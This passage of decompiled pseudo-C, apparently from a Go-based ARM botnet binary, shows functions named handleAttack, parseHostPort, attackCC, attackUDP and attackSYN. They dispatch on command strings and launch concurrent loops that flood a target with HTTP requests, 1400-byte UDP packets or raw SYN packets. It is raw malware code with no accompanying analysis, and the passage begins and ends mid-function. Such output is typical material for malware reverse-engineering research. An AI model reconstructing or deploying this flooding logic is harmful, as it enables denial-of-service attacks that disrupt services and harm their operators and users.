      local_7c = *(undefined4 *)(local_3c + 0x1c);
      local_38 = local_78;
      local_48 = local_74;
      local_4c = *(undefined4 *)(local_3c + 0x14);
      local_40 = *(undefined4 *)(local_3c + 0x10);
      FUN_000a42f0();
      if ((local_74 != 0) || (local_44 = local_78, (int)local_78 < 1)) {
        local_44 = &DAT_0000003c;
      }
      uVar1 = FUN_001254c0();
      uVar1 = FUN_00088f7c(uVar1,&local_80,auStack_18);
      FUN_00088f7c(uVar1,auStack_18,&local_80);
      local_6c = (undefined4)(ZEXT48(local_44) * (ulonglong)DAT_0026dba0);
      local_68 = DAT_0026dba0 * ((int)local_44 >> 0x1f) +
                 (int)(ZEXT48(local_44) * (ulonglong)DAT_0026dba0 >> 0x20);
      uVar1 = FUN_0012485c();
      FUN_00088f7c(uVar1,local_64,auStack_34);
      if (local_48 == 2) {
        if ((*local_38 == 'C') && (local_38[1] == 'C')) {
          local_80 = local_40;
          local_7c = local_4c;
          FUN_00088f7c(local_4c,auStack_34,&local_78);
          local_64[0] = in_stack_0000000c;
          FUN_0026dcdc();
        }
      }
      else if (local_48 == 3) {
        if (((*local_38 == 'S') && (local_38[1] == 'Y')) && (local_38[2] == 'N')) {
          local_80 = local_40;
          local_7c = local_4c;
          FUN_00088f7c(local_4c,auStack_34,&local_78);
          local_64[0] = in_stack_0000000c;
          FUN_0026ec58();
        }
        else if (((*local_38 == 'U') && (local_38[1] == 'D')) && (local_38[2] == 'P')) {
          local_80 = local_40;
          local_7c = local_4c;
          FUN_00088f7c(local_4c,auStack_34,&local_78);
          local_64[0] = in_stack_0000000c;
          FUN_0026e7a8();
        }
      }
      local_4d = 0;
      (*(code *)*local_4)();
      return;
    }
    return;
  }
  return;
}


// ---- main.handleAttack.deferwrap1 @ 0026dba4 ----

void FUN_0026dba4(void)

{
  int *piVar1;
  int unaff_r7;
  int unaff_r10;
  undefined4 local_8;
  undefined4 local_4;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    FUN_00086ccc();
  }
  piVar1 = *(int **)(unaff_r10 + 0x10);
  if ((piVar1 != (int *)0x0) && (&stack0x00000004 == (undefined1 *)*piVar1)) {
    *piVar1 = (int)&local_8;
  }
  local_8 = *(undefined4 *)(unaff_r7 + 4);
  local_4 = 0;
  thunk_FUN_000131d8();
  return;
}


// ---- main.parseHostPort @ 0026dc00 ----

void FUN_0026dc00(undefined4 param_1)

{
  int iVar1;
  uint uVar2;
  uint uVar3;
  int unaff_r10;
  undefined1 *puVar4;
  undefined4 unaff_lr;
  bool bVar5;
  
  do {
    if (*(undefined1 **)(unaff_r10 + 8) < register0x00000054) {
      puVar4 = (undefined1 *)((int)register0x00000054 + -0x1c);
      *(undefined4 *)((int)register0x00000054 + -0x1c) = unaff_lr;
      *(undefined4 *)((int)register0x00000054 + -0x18) =
           *(undefined4 *)((int)register0x00000054 + 4);
      *(undefined4 *)((int)register0x00000054 + -0x14) =
           *(undefined4 *)((int)register0x00000054 + 8);
      *(undefined4 *)((int)register0x00000054 + -0x10) = DAT_0026dcd8;
      *(undefined4 *)((int)register0x00000054 + -0xc) = 1;
      FUN_0009c2c0();
      iVar1 = *(int *)((int)register0x00000054 + -8);
      if (iVar1 < 1) goto LAB_0026dca0;
      uVar3 = iVar1 + 1;
      uVar2 = *(uint *)((int)register0x00000054 + 8);
      bVar5 = uVar2 == uVar3;
      if (uVar3 <= uVar2) {
        *(int *)((int)register0x00000054 + -4) = iVar1;
        *(uint *)((int)register0x00000054 + -0x18) =
             *(int *)((int)register0x00000054 + 4) + (uVar3 & (int)(1 - (uVar2 - iVar1)) >> 0x1f);
        *(uint *)((int)register0x00000054 + -0x14) = (uVar2 - iVar1) + -1;
        FUN_000a42f0();
        if (*(int *)((int)register0x00000054 + -0xc) == 0) {
          *(undefined4 *)((int)register0x00000054 + 0xc) =
               *(undefined4 *)((int)register0x00000054 + 4);
          *(undefined4 *)((int)register0x00000054 + 0x10) =
               *(undefined4 *)((int)register0x00000054 + -4);
          *(undefined4 *)((int)register0x00000054 + 0x14) =
               *(undefined4 *)((int)register0x00000054 + -0x10);
          return;
        }
LAB_0026dca0:
        *(undefined4 *)((int)register0x00000054 + 0xc) =
             *(undefined4 *)((int)register0x00000054 + 4);
        *(undefined4 *)((int)register0x00000054 + 0x10) =
             *(undefined4 *)((int)register0x00000054 + 8);
        *(undefined4 *)((int)register0x00000054 + 0x14) = 0x50;
        return;
      }
      param_1 = FUN_000888d0(uVar3);
      register0x00000054 = (BADSPACEBASE *)((int)register0x00000054 + -0x1c);
      if (bVar5) {
        register0x00000054 = (BADSPACEBASE *)puVar4;
      }
    }
    unaff_lr = 0x26dcd0;
    param_1 = FUN_00086d30(param_1);
  } while( true );
}


// ---- main.attackCC @ 0026dcdc ----

void FUN_0026dcdc(void)

{
  undefined4 *puVar1;
  int *piVar2;
  int *piVar3;
  int iVar4;
  char cVar5;
  undefined4 extraout_r1;
  int *extraout_r1_00;
  int *piVar6;
  int iVar7;
  undefined4 *extraout_r2;
  undefined4 *puVar8;
  undefined4 extraout_r2_00;
  undefined4 *extraout_r3;
  undefined4 uVar9;
  undefined4 *unaff_r8;
  int unaff_r10;
  undefined4 unaff_lr;
  longlong lVar10;
  undefined4 in_stack_00000004;
  int in_stack_00000008;
  int in_stack_00000020;
  undefined4 uVar11;
  int *in_stack_ffffffc8;
  undefined4 *puVar12;
  undefined1 *puVar13;
  char local_30;
  int local_2c;
  undefined4 local_28;
  undefined4 local_24;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    unaff_lr = 0x26e08c;
    FUN_00086d30();
  }
  FUN_0001e500();
  lVar10 = CONCAT44(in_stack_00000008,in_stack_ffffffc8);
  in_stack_ffffffc8[1] = in_stack_00000008;
  if (*DAT_0026e098 != 0) {
    lVar10 = FUN_000887f0();
    *unaff_r8 = in_stack_00000004;
  }
  puVar1 = (undefined4 *)lVar10;
  *puVar1 = in_stack_00000004;
  if (lVar10 < 0x700000000) {
    cVar5 = '\0';
  }
  else {
    in_stack_ffffffc8 = DAT_0026e09c;
    FUN_00013560();
    cVar5 = local_30;
  }
  if (cVar5 == '\0') {
    if ((int)puVar1[1] < 8) {
      local_30 = '\0';
    }
    else {
      in_stack_ffffffc8 = DAT_0026e0a0;
      FUN_00013560();
    }
    if (local_30 == '\0') {
      local_2c = puVar1[1];
      in_stack_ffffffc8 = DAT_0026e09c;
      FUN_0006f564();
      puVar1[1] = local_24;
      puVar8 = puVar1;
      if (*DAT_0026e098 != 0) {
        FUN_00088800();
        *unaff_r8 = extraout_r1;
        unaff_r8[1] = *extraout_r2;
        local_28 = extraout_r1;
        puVar8 = extraout_r2;
      }
      *puVar8 = local_28;
    }
  }
  FUN_0001e500();
  in_stack_ffffffc8[0x1c] = 200;
  in_stack_ffffffc8[0x1d] = 100;
  in_stack_ffffffc8[0x1f] = DAT_0026e0a8;
  in_stack_ffffffc8[0x20] = 6;
  *(undefined1 *)((int)in_stack_ffffffc8 + 0x6d) = 1;
  piVar2 = in_stack_ffffffc8;
  FUN_0001e500();
  *(undefined1 *)(piVar2 + 0x14) = 1;
  piVar3 = piVar2;
  if (*DAT_0026e098 != 0) {
    piVar2 = (int *)FUN_00088800();
    *unaff_r8 = piVar2;
    unaff_r8[1] = in_stack_ffffffc8[0x18];
  }
  in_stack_ffffffc8[0x18] = (int)piVar2;
  FUN_0001e500();
  *piVar3 = DAT_0026e0b4;
  piVar2 = piVar3;
  if (*DAT_0026e098 != 0) {
    piVar3 = (int *)FUN_000887f0();
    *unaff_r8 = in_stack_ffffffc8;
  }
  piVar3[1] = (int)in_stack_ffffffc8;
  piVar3[5] = DAT_0026e0b8;
  piVar3[6] = 1;
  FUN_0001e500();
  piVar2[1] = 1;
  puVar13 = DAT_0026e0bc;
  *piVar2 = (int)DAT_0026e0bc;
  uVar9 = puVar1[1];
  FUN_0009f148();
  if (-1 < local_2c) {
    piVar2[1] = 1;
    piVar6 = piVar2;
    if (*DAT_0026e098 != 0) {
      FUN_000887f0(1,piVar2,*piVar2);
      *unaff_r8 = extraout_r2_00;
      piVar6 = extraout_r1_00;
    }
    *piVar6 = DAT_0026e0c0;
  }
  FUN_0001e500();
  for (iVar7 = in_stack_00000020; 0 < iVar7; iVar7 = iVar7 + -1) {
    puVar12 = (undefined4 *)0x1;
    FUN_00092ca4();
    uVar11 = DAT_0026e0c8;
    FUN_0001e500();
    *puVar12 = DAT_0026e0cc;
    puVar8 = puVar12;
    if (*DAT_0026e098 != 0) {
      iVar4 = FUN_00088850();
      *unaff_r8 = uVar9;
      unaff_r8[1] = puVar1;
      unaff_r8[2] = *(undefined4 *)(iVar4 + 0x1c);
      unaff_r8[3] = piVar2;
      unaff_r8[4] = *(undefined4 *)(iVar4 + 0x20);
      unaff_r8[5] = piVar3;
      unaff_r8[6] = *(undefined4 *)(iVar4 + 0x24);
      puVar13 = &stack0x0000000c;
      uVar11 = DAT_0026e0d0;
      puVar8 = extraout_r3;
      FUN_00024910();
    }
    puVar12[1] = uVar9;
    FUN_00088f7c(puVar12,&stack0x0000000c,puVar12 + 2,puVar12 + 2,unaff_lr,uVar11,puVar8,puVar13);
    puVar12[7] = puVar1;
    puVar12[8] = piVar2;
    puVar12[9] = piVar3;
    FUN_0005ca98();
  }
  FUN_00092e58();
  return;
}


// ---- main.attackCC.func1 @ 0026e0d4 ----

void main_attackCC_func1(void)

{
  undefined4 uVar1;
  int *piVar2;
  undefined4 *puVar3;
  int iVar4;
  int unaff_r7;
  undefined4 *unaff_r8;
  int unaff_r10;
  uint uStack_c4;
  undefined4 *puStack_c0;
  undefined4 *puStack_bc;
  int iStack_b8;
  int *piStack_b4;
  int *piStack_b0;
  int *piStack_ac;
  undefined4 uStack_a8;
  int iStack_a4;
  int iStack_a0;
  char cStack_9c;
  undefined1 uStack_95;
  undefined4 uStack_94;
  uint uStack_90;
  int iStack_8c;
  int iStack_88;
  uint uStack_84;
  int iStack_80;
  int iStack_7c;
  undefined4 uStack_78;
  int iStack_74;
  undefined4 uStack_70;
  undefined4 uStack_6c;
  undefined4 uStack_68;
  undefined4 uStack_64;
  int iStack_60;
  uint uStack_5c;
  undefined4 uStack_58;
  undefined4 uStack_54;
  undefined4 uStack_50;
  int iStack_4c;
  undefined4 uStack_48;
  int iStack_44;
  undefined4 uStack_40;
  int iStack_3c;
  undefined1 auStack_38 [20];
  undefined4 *puStack_24;
  undefined4 *puStack_20;
  undefined4 *puStack_1c;
  undefined4 *puStack_18;
  int iStack_14;
  uint *puStack_10;
  uint *puStack_c;
  int iStack_8;
  undefined4 *puStack_4;
  
  while (&uStack_48 <= *(undefined4 **)(unaff_r10 + 8)) {
    FUN_00086ccc();
  }
  uStack_54 = *(undefined4 *)(unaff_r7 + 4);
  puStack_10 = *(uint **)(unaff_r7 + 0x1c);
  puStack_c = *(uint **)(unaff_r7 + 0x20);
  uStack_5c = *(uint *)(unaff_r7 + 0x24);
  uStack_58 = DAT_0026e6f4;
  puStack_4 = &uStack_58;
  uStack_95 = 1;
  iStack_8 = unaff_r7 + 8;
  while( true ) {
    uVar1 = FUN_001254c0();
    uVar1 = FUN_00088f7c(uVar1,&uStack_c4,auStack_38);
    uVar1 = FUN_00088f7c(uVar1,auStack_38,&uStack_c4);
    FUN_00088f7c(uVar1,iStack_8,&piStack_b0);
    FUN_00123744();
    if (cStack_9c == '\0') {
      uStack_95 = 0;
      (*(code *)*puStack_4)();
      return;
    }
    FUN_001487a0();
    uStack_84 = uStack_c4;
    iStack_88 = (int)puStack_c0;
    FUN_00088b88(0,&uStack_50);
    uStack_c4 = *puStack_10;
    puStack_c0 = (undefined4 *)puStack_10[1];
    FUN_0001b8f4();
    uStack_50 = DAT_0026e6f8;
    iStack_4c = (int)puStack_bc;
    uStack_c4 = *puStack_c;
    puStack_c0 = (undefined4 *)puStack_c[1];
    FUN_0001b8f4();
    uStack_48 = DAT_0026e6f8;
    iStack_44 = (int)puStack_bc;
    uStack_c4 = uStack_84;
    puStack_c0 = (undefined4 *)iStack_88;
    FUN_0001b838();
    uStack_40 = DAT_0026e6fc;
    iStack_3c = (int)puStack_bc;
    uStack_c4 = DAT_0026e700;
    puStack_c0 = (undefined4 *)0x8;
    puStack_bc = &uStack_50;
    iStack_b8 = 3;
    piStack_b4 = (int *)0x3;
    FUN_0013c924();
    uStack_c4 = DAT_0026e704;
    puStack_c0 = (undefined4 *)DAT_0026e708;
    puStack_bc = (undefined4 *)DAT_0026e70c;
    iStack_b8 = 3;
    piStack_b4 = piStack_b0;
    piStack_b0 = piStack_ac;
    piStack_ac = (int *)0x0;
    uStack_a8 = 0;
    FUN_0024f9b8();
    if (iStack_a0 != 0) break;
    uStack_c4 = *DAT_0026e710;
    iStack_7c = iStack_a4;
    FUN_0014883c();
    if (*DAT_0026e710 <= puStack_c0) {
      uVar1 = FUN_00088870();
      FUN_0004e188(uVar1);
      return;
    }
    uStack_94 = *(undefined4 *)(*DAT_0026e714 + (int)puStack_c0 * 8 + 4);
    uStack_78 = *(undefined4 *)(*DAT_0026e714 + (int)puStack_c0 * 8);
    uStack_c4 = DAT_0026e718;
    puStack_c0 = (undefined4 *)&DAT_0000000a;
    uStack_64 = *(undefined4 *)(iStack_7c + 0x1c);
    FUN_0020d5ac(uStack_78);
    iStack_14 = (int)puStack_bc;
    iStack_8c = iStack_b8;
    uStack_c4 = DAT_0026e71c;
    FUN_0001e500();
    puStack_c0[1] = uStack_94;
    puVar3 = puStack_c0;
    if (*DAT_0026e720 != 0) {
      puVar3 = (undefined4 *)FUN_000887f0();
      *unaff_r8 = uStack_78;
    }
    *puVar3 = uStack_78;
    uStack_c4 = DAT_0026e724;
    puStack_c0 = (undefined4 *)uStack_64;
    puStack_bc = (undefined4 *)iStack_14;
    iStack_b8 = iStack_8c;
    puStack_18 = puVar3;
    FUN_00023c00();
    piStack_b4[1] = 1;
    piStack_b4[2] = 1;
    piVar2 = piStack_b4;
    if (*DAT_0026e720 != 0) {
      piVar2 = (int *)FUN_00088800();
      *unaff_r8 = puStack_18;
      unaff_r8[1] = *piVar2;
    }
    *piVar2 = (int)puStack_18;
    uStack_68 = *(undefined4 *)(iStack_7c + 0x1c);
    uStack_c4 = DAT_0026e728;
    puStack_c0 = (undefined4 *)&DAT_00000006;
    FUN_0020d5ac(iStack_7c);
    iStack_14 = (int)puStack_bc;
    iStack_8c = iStack_b8;
    uStack_c4 = DAT_0026e71c;
    FUN_0001e500();
    puStack_1c = puStack_c0;
    puStack_c0[1] = 3;
    *puStack_c0 = DAT_0026e72c;
    uStack_c4 = DAT_0026e724;
    puStack_c0 = (undefined4 *)uStack_68;
    puStack_bc = (undefined4 *)iStack_14;
    iStack_b8 = iStack_8c;
    FUN_00023c00();
    piStack_b4[1] = 1;
    piStack_b4[2] = 1;
    piVar2 = piStack_b4;
    if (*DAT_0026e720 != 0) {
      piVar2 = (int *)FUN_00088800();
      *unaff_r8 = puStack_1c;
      unaff_r8[1] = *piVar2;
    }
    *piVar2 = (int)puStack_1c;
    uStack_6c = *(undefined4 *)(iStack_7c + 0x1c);
    uStack_c4 = DAT_0026e730;
    puStack_c0 = (undefined4 *)&DAT_0000000d;
    FUN_0020d5ac(iStack_7c);
    iStack_14 = (int)puStack_bc;
    iStack_8c = iStack_b8;
    uStack_c4 = DAT_0026e71c;
    FUN_0001e500();
    puStack_20 = puStack_c0;
    puStack_c0[1] = 8;
    *puStack_c0 = DAT_0026e734;
    uStack_c4 = DAT_0026e724;
    puStack_c0 = (undefined4 *)uStack_6c;
    puStack_bc = (undefined4 *)iStack_14;
    iStack_b8 = iStack_8c;
    FUN_00023c00();
    piStack_b4[1] = 1;
    piStack_b4[2] = 1;
    piVar2 = piStack_b4;
    if (*DAT_0026e720 != 0) {
      piVar2 = (int *)FUN_00088800();
      *unaff_r8 = puStack_20;
      unaff_r8[1] = *piVar2;
    }
    *piVar2 = (int)puStack_20;
    uStack_70 = *(undefined4 *)(iStack_7c + 0x1c);
    uStack_c4 = DAT_0026e738;
    puStack_c0 = (undefined4 *)&DAT_0000000a;
    FUN_0020d5ac(iStack_7c);
    iStack_14 = (int)puStack_bc;
    iStack_8c = iStack_b8;
    uStack_c4 = DAT_0026e71c;
    FUN_0001e500();
    puStack_24 = puStack_c0;
    puStack_c0[1] = 10;
    *puStack_c0 = DAT_0026e73c;
    uStack_c4 = DAT_0026e724;
    puStack_c0 = (undefined4 *)uStack_70;
    puStack_bc = (undefined4 *)iStack_14;
    iStack_b8 = iStack_8c;
    FUN_00023c00();
    piStack_b4[1] = 1;
    piStack_b4[2] = 1;
    piVar2 = piStack_b4;
    if (*DAT_0026e720 != 0) {
      piVar2 = (int *)FUN_00088800();
      *unaff_r8 = puStack_24;
      unaff_r8[1] = *piVar2;
    }
    *piVar2 = (int)puStack_24;
    uStack_c4 = uStack_5c;
    puStack_c0 = (undefined4 *)iStack_7c;
    FUN_0022f57c();
    if (iStack_b8 == 0) {
      iStack_80 = (int)puStack_bc;
      puVar3 = *(undefined4 **)((int)puStack_bc + 0x20);
      uStack_c4 = *DAT_0026e740;
      puStack_c0 = (undefined4 *)*DAT_0026e744;
      iVar4 = *(int *)((int)puStack_bc + 0x24);
      if (puVar3 != (undefined4 *)0x0) {
        puStack_c0 = *(undefined4 **)((int)puVar3 + 4);
        uStack_c4 = DAT_0026e748;
        uStack_90 = *DAT_0026e740;
        iStack_74 = *(int *)((int)puStack_bc + 0x24);
        iStack_60 = *DAT_0026e744;
        FUN_0001ba3c();
        puVar3 = puStack_bc;
        uStack_c4 = uStack_90;
        puStack_c0 = (undefined4 *)iStack_60;
        iVar4 = iStack_74;
      }
      piStack_b4 = (int *)0x0;
      piStack_b0 = (int *)0x0;
      piStack_ac = (int *)0x0;
      puStack_bc = puVar3;
      iStack_b8 = iVar4;
      FUN_00093834();
      uStack_c4 = *(uint *)(iStack_80 + 0x24);
      (**(code **)(*(int *)(iStack_80 + 0x20) + 0x10))();
    }
  }
  uStack_95 = 0;
  (*(code *)*puStack_4)();
  return;
}


// ---- main.attackCC.func1.deferwrap1 @ 0026e74c ----

void FUN_0026e74c(void)

{
  int *piVar1;
  int unaff_r7;
  int unaff_r10;
  undefined4 local_8;
  undefined4 local_4;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    FUN_00086ccc();
  }
  piVar1 = *(int **)(unaff_r10 + 0x10);
  if ((piVar1 != (int *)0x0) && (&stack0x00000004 == (undefined1 *)*piVar1)) {
    *piVar1 = (int)&local_8;
  }
  local_8 = *(undefined4 *)(unaff_r7 + 4);
  local_4 = 0xffffffff;
  FUN_00092ca4();
  return;
}


// ---- main.attackUDP @ 0026e7a8 ----

void FUN_0026e7a8(void)

{
  int iVar1;
  int iVar2;
  undefined4 *extraout_r3;
  undefined4 *unaff_r8;
  int unaff_r10;
  undefined4 unaff_lr;
  undefined4 in_stack_00000004;
  undefined4 in_stack_00000008;
  int in_stack_00000020;
  undefined4 uVar3;
  undefined4 *puVar4;
  undefined4 *puVar5;
  undefined1 *puVar6;
  undefined4 local_3c;
  int local_34;
  undefined4 local_30;
  undefined4 local_14 [2];
  undefined4 local_c;
  undefined4 local_4;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    unaff_lr = 0x26e9cc;
    FUN_00086d30();
  }
  FUN_0026dc00();
  FUN_00088b90(0,local_14,local_3c);
  FUN_0001b8f4();
  local_14[0] = DAT_0026e9d4;
  FUN_0001b7c4();
  local_c = DAT_0026e9d8;
  FUN_0013c924();
  FUN_001af728();
  if (local_34 == 0) {
    FUN_0006b348();
    uVar3 = 0x578;
    puVar6 = (undefined1 *)0x578;
    FUN_001488fc();
    FUN_0001e500();
    local_4 = uVar3;
    for (iVar2 = in_stack_00000020; 0 < iVar2; iVar2 = iVar2 + -1) {
      puVar4 = (undefined4 *)0x1;
      FUN_00092ca4();
      uVar3 = DAT_0026e9ec;
      FUN_0001e500();
      *puVar4 = DAT_0026e9f0;
      puVar5 = puVar4;
      if (*DAT_0026e9f4 != 0) {
        iVar1 = FUN_00088820();
        *unaff_r8 = local_4;
        unaff_r8[1] = 2;
        unaff_r8[2] = local_30;
        unaff_r8[3] = *(undefined4 *)(iVar1 + 0x20);
        puVar6 = &stack0x0000000c;
        uVar3 = DAT_0026e9f8;
        puVar5 = extraout_r3;
        FUN_00024910();
      }
      puVar4[1] = local_4;
      puVar4[2] = 2;
      FUN_00088f7c(puVar4,&stack0x0000000c,puVar4 + 3,puVar4 + 3,unaff_lr,uVar3,puVar5,puVar6);
      puVar4[9] = 0x578;
      puVar4[10] = 0x578;
      puVar4[8] = local_30;
      FUN_0005ca98();
    }
    FUN_00092e58();
    return;
  }
  return;
}


// ---- main.attackUDP.func1 @ 0026e9fc ----

void main_attackUDP_func1(void)

{
  undefined4 uVar1;
  int unaff_r7;
  int unaff_r10;
  undefined4 uStack_74;
  undefined4 uStack_70;
  undefined4 uStack_6c;
  undefined4 uStack_68;
  undefined4 uStack_64;
  int aiStack_60 [5];
  char cStack_4c;
  undefined1 uStack_45;
  undefined4 uStack_44;
  undefined4 uStack_40;
  undefined4 uStack_3c;
  undefined4 uStack_38;
  undefined1 auStack_34 [20];
  undefined4 uStack_1c;
  undefined4 uStack_18;
  undefined4 uStack_14;
  undefined4 uStack_10;
  int iStack_c;
  undefined4 *puStack_8;
  undefined4 *puStack_4;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    FUN_00086ccc();
  }
  puStack_4 = (undefined4 *)0x0;
  uStack_10 = *(undefined4 *)(unaff_r7 + 4);
  uStack_68 = *(undefined4 *)(unaff_r7 + 8);
  uStack_38 = *(undefined4 *)(unaff_r7 + 0x20);
  uStack_44 = *(undefined4 *)(unaff_r7 + 0x24);
  uStack_40 = *(undefined4 *)(unaff_r7 + 0x28);
  uStack_14 = DAT_0026eb9c;
  puStack_8 = &uStack_14;
  uStack_45 = 1;
  uStack_74 = DAT_0026eba0;
  uStack_70 = 3;
  uStack_6c = 0;
  FUN_001afa08();
  if (aiStack_60[0] == 0) {
    uStack_3c = uStack_64;
    uStack_1c = DAT_0026eba4;
    uStack_18 = uStack_64;
    puStack_4 = &uStack_1c;
    uStack_45 = 3;
    iStack_c = unaff_r7 + 0xc;
    while( true ) {
      uVar1 = FUN_001254c0();
      uVar1 = FUN_00088f7c(uVar1,&uStack_74,auStack_34);
      uVar1 = FUN_00088f7c(uVar1,auStack_34,&uStack_74);
      FUN_00088f7c(uVar1,iStack_c,aiStack_60);
      FUN_00123744();
      if (cStack_4c == '\0') break;
      uStack_74 = uStack_3c;
      uStack_70 = uStack_38;
      uStack_6c = uStack_44;
      uStack_68 = uStack_40;
      FUN_001a741c();
    }
    uStack_45 = 1;
    (*(code *)*puStack_4)();
    uStack_45 = 0;
    (*(code *)*puStack_8)();
    return;
  }
  uStack_45 = 0;
  (*(code *)*puStack_8)();
  return;
}


// ---- main.attackUDP.func1.deferwrap2 @ 0026eba8 ----

void FUN_0026eba8(void)

{
  int *piVar1;
  int unaff_r7;
  int unaff_r10;
  undefined4 local_c [3];
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    FUN_00086ccc();
  }
  piVar1 = *(int **)(unaff_r10 + 0x10);
  if ((piVar1 != (int *)0x0) && (&stack0x00000004 == (undefined1 *)*piVar1)) {
    *piVar1 = (int)local_c;
  }
  local_c[0] = *(undefined4 *)(unaff_r7 + 4);
  FUN_001a75a8();
  return;
}


// ---- main.attackUDP.func1.deferwrap1 @ 0026ebfc ----

void FUN_0026ebfc(void)

{
  int *piVar1;
  int unaff_r7;
  int unaff_r10;
  undefined4 local_8;
  undefined4 local_4;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    FUN_00086ccc();
  }
  piVar1 = *(int **)(unaff_r10 + 0x10);
  if ((piVar1 != (int *)0x0) && (&stack0x00000004 == (undefined1 *)*piVar1)) {
    *piVar1 = (int)&local_8;
  }
  local_8 = *(undefined4 *)(unaff_r7 + 4);
  local_4 = 0xffffffff;
  FUN_00092ca4();
  return;
}


// ---- main.attackSYN @ 0026ec58 ----

void FUN_0026ec58(void)

{
  int iVar1;
  undefined1 **ppuVar2;
  undefined1 *puVar4;
  undefined1 *puVar5;
  undefined4 *puVar7;
  undefined4 *extraout_r3;
  undefined4 *unaff_r8;
  int unaff_r10;
  undefined4 unaff_lr;
  undefined4 *in_stack_00000008;
  int in_stack_00000020;
  undefined4 uVar8;
  undefined4 *puVar9;
  undefined1 *local_ac;
  undefined4 *local_a8;
  undefined4 *local_a4;
  undefined4 local_a0;
  undefined4 local_9c;
  int local_94;
  undefined1 local_89;
  undefined1 auStack_88 [16];
  undefined1 auStack_78 [16];
  undefined4 local_68;
  undefined4 local_64;
  undefined1 *local_60;
  undefined4 local_5c;
  int local_58;
  undefined4 *local_54;
  undefined4 *local_50;
  undefined4 local_4c;
  undefined4 *local_48;
  undefined1 *local_44;
  undefined4 *local_40;
  undefined1 *local_3c;
  undefined4 *local_38;
  undefined4 *local_34;
  undefined1 *local_30;
  undefined4 local_2c;
  undefined1 *local_28;
  undefined4 local_24;
  undefined1 *local_20;
  undefined4 *local_1c;
  undefined4 *local_18;
  undefined4 *local_14;
  undefined4 *local_10;
  undefined4 *local_c;
  undefined4 *local_8;
  undefined4 *local_4;
  undefined1 **ppuVar3;
  undefined1 *puVar6;
  
  while (&local_38 <= *(undefined4 ***)(unaff_r10 + 8)) {
    unaff_lr = 0x26f104;
    FUN_00086d30();
  }
  local_4 = (undefined4 *)0x0;
  local_89 = 0;
  FUN_0026dc00();
  local_30 = local_ac;
  local_54 = local_a8;
  local_60 = (undefined1 *)local_a4;
  FUN_0001e500();
  local_8 = in_stack_00000008;
  FUN_001a113c();
  ppuVar3 = &local_ac;
  puVar6 = auStack_88;
  do {
    ppuVar2 = (undefined1 **)((int)ppuVar3 + 1);
    *puVar6 = *(undefined1 *)ppuVar3;
    ppuVar3 = ppuVar2;
    puVar6 = puVar6 + 1;
  } while ((int)ppuVar2 <= (int)&local_a0 + 3);
  puVar6 = auStack_88;
  puVar5 = auStack_78;
  do {
    puVar4 = puVar6 + 1;
    *puVar5 = *puVar6;
    puVar6 = puVar4;
    puVar5 = puVar5 + 1;
  } while ((int)puVar4 <= (int)(auStack_88 + 0xf));
  puVar6 = auStack_78;
  puVar9 = local_8;
  do {
    puVar5 = puVar6 + 1;
    *(undefined1 *)puVar9 = *puVar6;
    puVar6 = puVar5;
    puVar9 = (undefined4 *)((int)puVar9 + 1);
  } while ((int)puVar5 <= (int)(auStack_78 + 0xf));
  if ((char)local_9c == '\0') {
    iVar1 = 0;
    local_34 = (undefined4 *)0x0;
  }
  else {
    iVar1 = 0x10;
    local_34 = local_8;
  }
  if (iVar1 == 4) {
    local_68 = 4;
  }
  else {
    if (iVar1 == 0x10) {
      for (iVar1 = 0; iVar1 < 10; iVar1 = iVar1 + 1) {
        if (*(char *)((int)local_34 + iVar1) != '\0') goto LAB_0026f09c;
      }
      if ((*(char *)((int)local_34 + 10) == -1) && (*(char *)((int)local_34 + 0xb) == -1)) {
        local_34 = local_34 + 3;
        local_68 = 4;
        goto LAB_0026ed60;
      }
    }
LAB_0026f09c:
    local_34 = (undefined4 *)0x0;
    local_68 = 0;
  }
LAB_0026ed60:
  if (local_34 == (undefined4 *)0x0) {
    return;
  }
  local_ac = (undefined1 *)0x6;
  local_64 = local_68;
  FUN_001193e4();
  if (local_a4 == (undefined4 *)0x0) {
    local_50 = local_a8;
    local_4c = DAT_0026f110;
    local_48 = local_a8;
    local_4 = &local_4c;
    local_89 = 1;
    local_5c = 1;
    puVar9 = (undefined4 *)0x0;
    local_ac = (undefined1 *)0x3;
    local_a8 = &local_5c;
    local_a4 = (undefined4 *)0x4;
    FUN_001192dc();
    FUN_0001e500();
    local_14 = puVar9;
    FUN_0001e500();
    local_10 = puVar9;
    FUN_0001e500();
    iVar1 = in_stack_00000020;
    local_c = puVar9;
    while (0 < iVar1) {
      puVar9 = (undefined4 *)0x1;
      local_58 = iVar1;
      FUN_00092ca4();
      uVar8 = DAT_0026f11c;
      FUN_0001e500();
      *puVar9 = DAT_0026f120;
      puVar7 = puVar9 + 4;
      local_18 = puVar9;
      if (*DAT_0026f124 != 0) {
        local_1c = puVar9 + 4;
        iVar1 = FUN_00088860();
        *unaff_r8 = local_14;
        unaff_r8[1] = local_30;
        unaff_r8[2] = local_34;
        unaff_r8[3] = *(undefined4 *)(iVar1 + 0x24);
        unaff_r8[4] = local_10;
        unaff_r8[5] = *(undefined4 *)(iVar1 + 0x38);
        unaff_r8[6] = local_c;
        unaff_r8[7] = *(undefined4 *)(iVar1 + 0x3c);
        local_ac = &stack0x0000000c;
        uVar8 = DAT_0026f128;
        puVar9 = extraout_r3;
        FUN_00024910();
        puVar7 = local_1c;
      }
      local_18[1] = local_14;
      local_18[3] = local_54;
      local_18[2] = local_30;
      FUN_00088f7c(local_18,&stack0x0000000c,puVar7,puVar7,unaff_lr,uVar8,puVar9);
      unaff_r8 = local_34;
      local_18[10] = local_68;
      local_18[0xb] = local_64;
      local_18[9] = local_34;
      local_18[0xc] = local_60;
      local_18[0xd] = local_50;
      local_18[0xe] = local_10;
      local_18[0xf] = local_c;
      FUN_0005ca98();
      iVar1 = local_58 + -1;
    }
    FUN_00092e58();
    thunk_FUN_000130bc();
    local_3c = local_ac;
    local_38 = puVar9;
    thunk_FUN_000130bc();
    local_44 = local_ac;
    local_40 = puVar9;
    FUN_00088b90(0,&local_2c);
    FUN_0001b838();
    local_2c = DAT_0026f118;
    local_28 = local_ac;
    FUN_0001b838();
